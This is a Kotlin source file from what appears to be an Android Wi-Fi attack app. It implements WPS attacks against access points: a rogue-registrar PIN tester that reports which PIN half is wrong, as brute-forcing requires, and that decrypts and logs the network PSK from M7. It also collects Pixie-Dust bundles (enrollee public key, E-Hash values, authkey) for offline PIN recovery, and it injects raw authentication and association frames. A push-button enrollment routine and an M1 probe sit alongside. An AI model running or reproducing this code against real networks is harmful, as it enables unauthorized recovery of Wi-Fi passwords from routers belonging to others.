package li.power.app.wifitandroid.campaign

import kotlinx.coroutines.*
import kotlinx.coroutines.channels.Channel
import li.power.app.wifitandroid.dot11.*
import li.power.app.wifitandroid.dot11.wsc.*
import li.power.app.wifitandroid.model.AccessPoint
import java.math.BigInteger

enum class WpsPinResult { SUCCESS, FIRST_HALF_WRONG, SECOND_HALF_WRONG, TIMEOUT, PROTO_ERROR, ABORTED }

data class WpsAttempt(
    val result: WpsPinResult, val pin: String = "", val psk: String? = null, val ssid: String? = null,
    val detail: String = "", val configError: Int? = null, val reachedM1: Boolean = false,
    val viaTimeout: Boolean = false, val refused: Boolean = false, val pixie: PixieBundle? = null,
    val pixieOnly: Boolean = false
)

data class WpsPbcResult(
    val success: Boolean, val psk: String? = null, val ssid: String? = null,
    val detail: String = "", val configError: Int? = null, val pixie: PixieBundle? = null
)

data class WpsProbeResult(val attrs: Map<Int, ByteArray>? = null, val detail: String = "")

private class WpsChannel(private val host: CampaignHost, private val bssid: ByteArray, private val ourMac: ByteArray) : AutoCloseable {
    private val queue = Channel<ByteArray>(Channel.UNLIMITED)
    private val sub: AutoCloseable = host.addFrameObserver { pkt ->
        val raw = pkt.raw
        if (raw.size >= 24 && raw.copyOfRange(4, 10).contentEquals(ourMac) && raw.copyOfRange(10, 16).contentEquals(bssid)) {
            queue.trySend(raw)
        }
    }

    suspend fun recv(timeoutMs: Long): ByteArray? = withTimeoutOrNull(timeoutMs.coerceAtLeast(1)) {
        queue.receive()
    }

    fun send1x(payload: ByteArray): ByteArray {
        val frame = WscMessages.buildDataFrame(bssid, ourMac, bssid, payload)
        host.sendFrame(frame)
        return frame
    }

    override fun close() { sub.close(); queue.close() }
}

object WpsFlows {
    const val CONFIG_ERROR_SETUP_LOCKED = 15
    private var UUID_E = WscCrypto.randomBytes(16)

    private fun attrU16(attrs: Map<Int, ByteArray>, key: Int): Int? {
        val v = attrs[key] ?: return null
        return if (v.size >= 2) ((v.u8(0) shl 8) or v.u8(1)) else null
    }
    private fun attrU8(attrs: Map<Int, ByteArray>, key: Int): Int? = attrs[key]?.takeIf { it.isNotEmpty() }?.u8(0)
    private fun displaySsid(bytes: ByteArray?): String? = bytes?.let { ssidText(it) }

    fun configErrorName(code: Int?): String = when (code) {
        null -> "none"
        0 -> "No Error"; 1 -> "OOB Interface Read Error"; 2 -> "Decryption CRC Failure"; 3 -> "2.4GHz chan not supported"
        4 -> "5GHz chan not supported"; 5 -> "Signal too weak"; 6 -> "Network auth failure"; 7 -> "Network assoc failure"
        8 -> "No DHCP response"; 9 -> "Failed DHCP config"; 10 -> "IP address conflict"; 11 -> "Couldn't reach Registrar"
        12 -> "Multiple PBC sessions"; 13 -> "Rogue activity suspected"; 14 -> "Device busy"; 15 -> "Setup Locked"
        16 -> "Message Timeout"; 17 -> "Registration Session Timeout"; 18 -> "Device Password Auth Failure"
        else -> "unknown(0x%02x)".format(code)
    }

    private fun eapolStartWait(wsc20: Boolean): Long = if (wsc20) 2000 else 1000

    private fun isDeauthOrDisassoc(frame: ByteArray): Boolean {
        if (frame.size < 24) return false
        val fc0 = frame.u8(0)
        if (((fc0 and 0x0C) shr 2) != 0) return false
        val subtype = (fc0 and 0xF0) ushr 4
        return subtype == 0x0A || subtype == 0x0C
    }

    private fun deauthReason(frame: ByteArray): Int? = if (frame.size >= 26) frame.le16(24) else null

    suspend fun associate(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, trailerIes: ByteArray): Boolean {
        val bssid = strToMac(ap.bssid)
        var authStatus: Int? = null
        var assocStatus: Int? = null
        var assocOk = false
        val sub = host.addFrameObserver { pkt ->
            if (pkt.raw.size < 24) return@addFrameObserver
            if (!pkt.raw.copyOfRange(4, 10).contentEquals(ourMac) || !pkt.raw.copyOfRange(10, 16).contentEquals(bssid)) return@addFrameObserver
            when (pkt) {
                is AssocRespPacket -> { assocStatus = pkt.status; if (pkt.status == 0) assocOk = true }
                is AuthPacket -> authStatus = pkt.status
                is DeauthPacket -> { assocOk = false; if (assocStatus == null) assocStatus = -1 }
                else -> {}
            }
        }
        try {
            val auth = authReq(bssid, ourMac)
            val assoc = assocReq(bssid, ourMac, ap.ssidBytes ?: ByteArray(0), trailerIes, ap.channel, null, ap.lastBeaconFrame)
            for (attempt in 1..3) {
                if (host.stopFlag.get()) return false
                authStatus = null; assocStatus = null; assocOk = false
                var sentAuth = 0
                val d1 = System.currentTimeMillis() + 1000
                while (System.currentTimeMillis() < d1 && authStatus == null && !host.stopFlag.get()) {
                    host.sendFrame(auth); sentAuth++
                    val until = minOf(System.currentTimeMillis() + 200, d1)
                    while (System.currentTimeMillis() < until && authStatus == null) delay(10)
                }
                if (authStatus != null && authStatus != 0) return false
                val d2 = System.currentTimeMillis() + 1500
                while (System.currentTimeMillis() < d2 && assocStatus == null && !host.stopFlag.get()) {
                    host.sendFrame(assoc)
                    val until = minOf(System.currentTimeMillis() + 200, d2)
                    while (System.currentTimeMillis() < until && assocStatus == null) delay(10)
                }
                if (assocOk) return true
                if (assocStatus != null) return false
            }
            return false
        } finally { sub.close() }
    }

    private suspend fun sendAndRecv(ch: WpsChannel, frame: ByteArray, timeoutMs: Long): ByteArray? {
        ch.send1x(frame); return ch.recv(timeoutMs)
    }

    suspend fun tryPin(
        host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, pin: String,
        channels: Int? = null, collectPixieOnly: Boolean = false,
        msgTimeoutMs: Long = 2500, overallTimeoutMs: Long = 25000
    ): WpsAttempt {
        val bssid = strToMac(ap.bssid)
        val wsc20 = ap.wpsVersion == "2.0"
        val (priv, pkr) = WscCrypto.dhGenerateKeypair()
        val nonceR = WscCrypto.randomBytes(WscCrypto.NONCE_LEN)
        val uuidR = WscCrypto.randomBytes(16)
        val rS1 = WscCrypto.randomBytes(WscCrypto.SECRET_NONCE_LEN)
        val rS2 = WscCrypto.randomBytes(WscCrypto.SECRET_NONCE_LEN)
        var pke: ByteArray? = null; var nonceE: ByteArray? = null; var macE: ByteArray? = null
        var authkey: ByteArray? = null; var keywrapkey: ByteArray? = null
        var psk1: ByteArray? = null; var psk2: ByteArray? = null
        var pixie: PixieBundle? = null
        var lastSent: String? = null
        var highestMt = 0
        var reachedM1 = false
        var resendsLeft = 2
        var last1x: ByteArray? = null
        var identityReqs = 0
        var lastIdentityId: Int? = null
        val ch = WpsChannel(host, bssid, ourMac)
        fun out(result: WpsPinResult, detail: String = "", configError: Int? = null, viaTimeout: Boolean = false,
                refused: Boolean = false, psk: String? = null, ssid: String? = null, pixieOnly: Boolean = false) =
            WpsAttempt(result, pin, psk, ssid, detail, configError, reachedM1, viaTimeout, refused, pixie, pixieOnly)
        try {
            val overallDeadline = System.currentTimeMillis() + overallTimeoutMs
            var startPending = true
            var timeoutMs = eapolStartWait(wsc20)
            while (System.currentTimeMillis() < overallDeadline) {
                if (host.stopFlag.get()) return out(WpsPinResult.ABORTED, "stopped")
                val frame = ch.recv(minOf(timeoutMs, overallDeadline - System.currentTimeMillis()))
                if (frame == null && startPending) {
                    startPending = false
                    val f = ch.send1x(WscMessages.eapolStart()); last1x = f
                    host.log("[WPS] -> EAPOL-Start (pin $pin)")
                    timeoutMs = 2000
                    continue
                }
                if (frame != null && frame.size >= 33) startPending = false
                if (!startPending) timeoutMs = msgTimeoutMs
                if (frame == null) {
                    val last = last1x
                    if (resendsLeft > 0 && last != null) {
                        resendsLeft--
                        host.sendFrame(last)
                        continue
                    }
                    return when (lastSent) {
                        "M4" -> out(WpsPinResult.FIRST_HALF_WRONG, "no reply after M4", viaTimeout = true)
                        "M6" -> out(WpsPinResult.SECOND_HALF_WRONG, "no reply after M6", viaTimeout = true)
                        else -> if (identityReqs >= 8) out(WpsPinResult.TIMEOUT, "stalled at ID ${identityReqs}x, no M1", refused = true)
                        else out(WpsPinResult.TIMEOUT, "no reply")
                    }
                }
                val p = WscMessages.parseRxFrame(frame)
                if (p == null) {
                    if (isDeauthOrDisassoc(frame)) {
                        host.log("[WPS] <- ${if (frame.u8(0) and 0xF0 == 0xA0) "DISASSOC" else "DEAUTH"} reason=${reasonDescription(deauthReason(frame))}")
                        return out(WpsPinResult.TIMEOUT, "deauth/disassoc", refused = !reachedM1)
                    }
                    continue
                }
                if (p.isIdentityRequest && highestMt == 0) {
                    identityReqs++
                    if (identityReqs == 1) host.log("[WPS] <- EAP-Req/Identity (id ${p.eapId}); -> Identity response")
                    lastIdentityId = p.eapId
                    val f = ch.send1x(WscMessages.eapIdentityResponse(p.eapId, WscMessages.REGISTRAR_IDENTITY))
                    last1x = f; resendsLeft = 2
                    continue
                }
                if (p.isEapFailure || p.wscMsgType == WscMessages.WPS_WSC_NACK) {
                    val ce = attrU16(p.attrs, WscMessages.ATTR_CONFIG_ERROR)
                    host.log("[WPS] <- ${if (p.isEapFailure) "EAP-FAIL" else "WSC_NACK"} config_error=${configErrorName(ce)} (last_sent=$lastSent)")
                    return when (lastSent) {
                        "M4" -> out(WpsPinResult.FIRST_HALF_WRONG, "NACK after M4", configError = ce)
                        "M6" -> out(WpsPinResult.SECOND_HALF_WRONG, "NACK after M6", configError = ce)
                        else -> out(WpsPinResult.PROTO_ERROR, "rejected before PIN answer", configError = ce, refused = p.isEapFailure && !reachedM1)
                    }
                }
                val mt = p.wscMsgType
                if (mt != 0 && mt < highestMt) continue
                if (mt == WscMessages.WPS_M1 || mt == WscMessages.WPS_M3 || mt == WscMessages.WPS_M5 || mt == WscMessages.WPS_M7) {
                    highestMt = mt; resendsLeft = 2
                }
                when (mt) {
                    WscMessages.WPS_M1 -> {
                        reachedM1 = true
                        val pk = p.attrs[WscMessages.ATTR_PUBLIC_KEY]
                        val ne = p.attrs[WscMessages.ATTR_ENROLLEE_NONCE]
                        val me = p.attrs[WscMessages.ATTR_MAC_ADDR] ?: bssid
                        if (pk == null || ne == null) return out(WpsPinResult.PROTO_ERROR, "M1 missing PKe/nonce")
                        pke = pk; nonceE = ne; macE = me
                        val shared = WscCrypto.dhSharedSecret(pk, priv)
                        val (ak, kw, _) = WscCrypto.deriveKeys(shared, ne, me, nonceR)
                        authkey = ak; keywrapkey = kw
                        val (p1, p2) = WscCrypto.derivePsk(ak, pin); psk1 = p1; psk2 = p2
                        val m2 = WscMessages.buildM2(ne, nonceR, uuidR, pkr, ak, p.rawWscAttrs, rfBandFor(ap.channel), wsc20)
                        val f = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m2)); last1x = f
                        host.log("[WPS] <- M1 (id ${p.eapId}, ${p.rawWscAttrs.size}B); -> M2")
                    }
                    WscMessages.WPS_M3 -> {
                        val ak = authkey ?: return out(WpsPinResult.PROTO_ERROR, "M3 before keys")
                        val eh1 = p.attrs[WscMessages.ATTR_E_HASH1]; val eh2 = p.attrs[WscMessages.ATTR_E_HASH2]
                        if (eh1 != null && eh2 != null && pke != null) {
                            pixie = PixieBundle(pke!!, pkr, eh1, eh2, nonceE ?: ByteArray(16), ak)
                        }
                        if (collectPixieOnly) {
                            val nack = WscMessages.buildWscNack(nonceE ?: ByteArray(16), nonceR)
                            ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_NACK, nack))
                            host.log("[WPS] <- M3 (id ${p.eapId}); captured Pixie bundle")
                            return out(WpsPinResult.PROTO_ERROR, "pixie-only", pixieOnly = true)
                        }
                        val m4 = WscMessages.buildM4(nonceE ?: ByteArray(16), rS1, rS2, psk1!!, psk2!!, pke!!, pkr, ak, keywrapkey!!, p.rawWscAttrs, wsc20)
                        val f = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m4)); last1x = f
                        lastSent = "M4"
                        host.log("[WPS] <- M3 (id ${p.eapId}); -> M4 (revealing R-S1, testing first half)")
                    }
                    WscMessages.WPS_M5 -> {
                        val ak = authkey ?: return out(WpsPinResult.PROTO_ERROR, "M5 before keys")
                        val m6 = WscMessages.buildM6(nonceE ?: ByteArray(16), rS2, ak, keywrapkey!!, p.rawWscAttrs, wsc20)
                        val f = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m6)); last1x = f
                        lastSent = "M6"
                        host.log("[WPS] <- M5 (id ${p.eapId}) first half CORRECT; -> M6 (testing second half)")
                    }
                    WscMessages.WPS_M7 -> {
                        val kw = keywrapkey ?: return out(WpsPinResult.PROTO_ERROR, "M7 before keys")
                        val enc = p.attrs[WscMessages.ATTR_ENCR_SETTINGS]
                        val creds = if (enc != null) WscMessages.extractM7Credentials(enc, kw) else null
                        val psk = creds?.get("network_key")?.toString(Charsets.UTF_8)
                        val ssid = displaySsid(creds?.get("ssid"))
                        val nack = WscMessages.buildWscNack(nonceE ?: ByteArray(16), nonceR)
                        ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_NACK, nack))
                        host.log("[WPS] <- M7 (id ${p.eapId}) SUCCESS; PSK=$psk")
                        return out(WpsPinResult.SUCCESS, "success", psk = psk, ssid = ssid)
                    }
                    WscMessages.WPS_M2D -> return out(WpsPinResult.PROTO_ERROR, "M2D (AP has no registrar)")
                    else -> { }
                }
            }
            return out(WpsPinResult.TIMEOUT, "exchange did not converge")
        } finally { ch.close() }
    }

    private fun rfBandFor(channel: Int) = WscMessages.rfBandForChannel(channel)

    suspend fun runPbc(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray): WpsPbcResult {
        val bssid = strToMac(ap.bssid)
        val wsc20 = ap.wpsVersion == "2.0"
        val (priv, pke) = WscCrypto.dhGenerateKeypair()
        val nonceE = WscCrypto.randomBytes(WscCrypto.NONCE_LEN)
        val eS1 = WscCrypto.randomBytes(WscCrypto.SECRET_NONCE_LEN)
        val eS2 = WscCrypto.randomBytes(WscCrypto.SECRET_NONCE_LEN)
        val macE = ourMac
        var pkr: ByteArray? = null; var nonceR: ByteArray? = null; var authkey: ByteArray? = null; var keywrapkey: ByteArray? = null
        var highestMt = 0; var sentM1 = false; var resendsLeft = 2; var last1x: ByteArray? = null
        var pixie: PixieBundle? = null; var lastEapId: Int? = null
        val ch = WpsChannel(host, bssid, ourMac)
        try {
            val deadline = System.currentTimeMillis() + 30000
            var startPending = true; var timeoutMs = eapolStartWait(wsc20)
            while (System.currentTimeMillis() < deadline) {
                if (host.stopFlag.get()) return WpsPbcResult(false, detail = "stopped by user")
                val frame = ch.recv(minOf(timeoutMs, deadline - System.currentTimeMillis()))
                if (frame == null && startPending) {
                    startPending = false
                    last1x = ch.send1x(WscMessages.eapolStart())
                    host.log("[WPS-PBC] -> EAPOL-Start")
                    timeoutMs = 2000
                    continue
                }
                if (!startPending) timeoutMs = 3000
                if (frame == null) {
                    val last = last1x
                    if (resendsLeft > 0 && last != null) { resendsLeft--; host.sendFrame(last); continue }
                    return WpsPbcResult(false, detail = "no EAP response")
                }
                resendsLeft = 2
                val p = WscMessages.parseRxFrame(frame)
                if (p == null) {
                    if (isDeauthOrDisassoc(frame)) return WpsPbcResult(false, detail = "deauth reason=${reasonDescription(deauthReason(frame))}")
                    continue
                }
                lastEapId = p.eapId
                if (p.isIdentityRequest) {
                    if (!sentM1) last1x = ch.send1x(WscMessages.eapIdentityResponse(p.eapId, WscMessages.ENROLLEE_IDENTITY))
                    continue
                }
                if (p.isEapFailure || p.wscMsgType == WscMessages.WPS_WSC_NACK || p.wscMsgType == WscMessages.WPS_M2D) {
                    val ce = attrU16(p.attrs, WscMessages.ATTR_CONFIG_ERROR)
                    return WpsPbcResult(false, detail = "${if (p.isEapFailure) "EAP-FAIL" else if (p.wscMsgType == WscMessages.WPS_M2D) "M2D" else "NACK"}: ${configErrorName(ce)}", configError = ce)
                }
                if (p.wscOpcode == WscMessages.WSC_START && p.wscMsgType == 0) {
                    if (!sentM1) {
                        val m1 = WscMessages.buildM1(UUID_E, macE, nonceE, pke, rfBandFor(ap.channel), wsc20, WscMessages.DEV_PW_PUSHBUTTON)
                        last1x = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m1))
                        sentM1 = true
                        host.log("[WPS-PBC] <- WSC_Start; -> M1")
                    }
                    continue
                }
                val mt = p.wscMsgType
                if (mt != 0 && mt < highestMt) continue
                if (mt in listOf(WscMessages.WPS_M2, WscMessages.WPS_M4, WscMessages.WPS_M6, WscMessages.WPS_M8)) highestMt = mt
                when (mt) {
                    WscMessages.WPS_M2 -> {
                        val pk = p.attrs[WscMessages.ATTR_PUBLIC_KEY]; val nr = p.attrs[WscMessages.ATTR_REGISTRAR_NONCE]
                        if (pk == null || nr == null) return WpsPbcResult(false, detail = "M2 missing PKr/nonce")
                        pkr = pk; nonceR = nr
                        val shared = WscCrypto.dhSharedSecret(pk, priv)
                        val (ak, kw, _) = WscCrypto.deriveKeys(shared, nonceE, macE, nr)
                        authkey = ak; keywrapkey = kw
                        val (p1, p2) = WscCrypto.derivePsk(ak, WscMessages.PBC_PASSWORD)
                        val m3 = WscMessages.buildM3Enrollee(nr, eS1, eS2, p1, p2, pke, pk, ak, p.rawWscAttrs)
                        last1x = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m3))
                        host.log("[WPS-PBC] <- M2; -> M3 (E-Hash1/2)")
                    }
                    WscMessages.WPS_M4 -> {
                        val ak = authkey ?: return WpsPbcResult(false, detail = "M4 before keys")
                        val eh1 = p.attrs[WscMessages.ATTR_E_HASH1]; val eh2 = p.attrs[WscMessages.ATTR_E_HASH2]
                        val m5 = WscMessages.buildM5Enrollee(nonceR!!, eS1, ak, keywrapkey!!, p.rawWscAttrs)
                        last1x = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m5))
                        host.log("[WPS-PBC] <- M4; -> M5 (revealing E-S1)")
                    }
                    WscMessages.WPS_M6 -> {
                        val ak = authkey ?: return WpsPbcResult(false, detail = "M6 before keys")
                        val m7 = WscMessages.buildM7Enrollee(nonceR!!, eS2, ak, keywrapkey!!, p.rawWscAttrs)
                        last1x = ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_MSG, m7))
                        host.log("[WPS-PBC] <- M6; -> M7 (revealing E-S2)")
                    }
                    WscMessages.WPS_M8 -> {
                        val kw = keywrapkey ?: return WpsPbcResult(false, detail = "M8 before keys")
                        val enc = p.attrs[WscMessages.ATTR_ENCR_SETTINGS]
                        val creds = if (enc != null) WscMessages.extractM8Credentials(enc, kw) else null
                        val done = WscMessages.buildWscDone(nonceE, nonceR ?: ByteArray(16))
                        ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_DONE, done))
                        if (creds == null || creds["network_key"] == null) return WpsPbcResult(false, detail = "M8 had no Network Key")
                        val psk = creds["network_key"]!!.toString(Charsets.UTF_8)
                        val ssid = displaySsid(creds["ssid"])
                        host.log("[WPS-PBC] <- M8; PBC credential decrypted")
                        return WpsPbcResult(true, psk = psk, ssid = ssid, detail = "success")
                    }
                    else -> { }
                }
            }
            return WpsPbcResult(false, detail = "exchange did not converge")
        } finally { ch.close() }
    }

    suspend fun probeM1(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray): WpsProbeResult {
        val bssid = strToMac(ap.bssid)
        val ch = WpsChannel(host, bssid, ourMac)
        try {
            val deadline = System.currentTimeMillis() + 4000
            var last: ByteArray? = null; var resends = 8
            while (System.currentTimeMillis() < deadline) {
                if (host.stopFlag.get()) return WpsProbeResult(detail = "stopped")
                val frame = ch.recv(350)
                if (frame == null) {
                    val l = last ?: ch.send1x(WscMessages.eapolStart()).also { last = it }
                    if (resends > 0) { resends--; host.sendFrame(l) }
                    continue
                }
                resends = 8
                val p = WscMessages.parseRxFrame(frame) ?: continue
                if (p.isIdentityRequest) {
                    last = ch.send1x(WscMessages.eapIdentityResponse(p.eapId, WscMessages.REGISTRAR_IDENTITY))
                } else if (p.wscMsgType == WscMessages.WPS_M1) {
                    val nonceE = p.attrs[WscMessages.ATTR_ENROLLEE_NONCE] ?: ByteArray(16)
                    val nack = WscMessages.buildWscNack(nonceE, WscCrypto.randomBytes(16))
                    ch.send1x(WscMessages.eapWscResponse(p.eapId, WscMessages.WSC_NACK, nack))
                    return WpsProbeResult(p.attrs, "ok")
                }
            }
            return WpsProbeResult(detail = "no WPS M1 response")
        } finally { ch.close() }
    }
}
